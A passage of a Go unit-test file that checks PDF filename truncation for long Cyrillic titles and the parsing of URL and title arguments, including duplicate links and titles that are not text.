		{strings.Repeat("дълго ", 40), "x.pdf", strings.TrimSpace(string([]rune(strings.Repeat("дълго ", 40))[:maxLibraryNameRunes])) + ".pdf"},
	} {
		assert.Equal(t, c.want, libraryFileName(c.title, c.doc), "%q", c.title)
	}
}

func TestTheNamesArgumentIsRead(t *testing.T) {
	links, names, err := urlListArg(map[string]interface{}{"urls": "https://a.org/x.pdf", "name": " Заглавие "})
	require.NoError(t, err)
	assert.Equal(t, []string{"https://a.org/x.pdf"}, links)
	assert.Equal(t, map[string]string{"https://a.org/x.pdf": "Заглавие"}, names)

	_, names, err = urlListArg(map[string]interface{}{"urls": []interface{}{"https://a.org/x", "https://a.org/x", "https://b.org/y"}, "names": []interface{}{"A", "dup", "B"}})
	require.NoError(t, err)
	assert.Equal(t, map[string]string{"https://a.org/x": "A", "https://b.org/y": "B"}, names, "a repeated link keeps its first title")

	_, names, err = urlListArg(map[string]interface{}{"urls": []interface{}{"https://a.org/x"}, "names": []interface{}{7}})
	require.NoError(t, err)
	assert.Empty(t, names, "a title that is not text is left out")
}
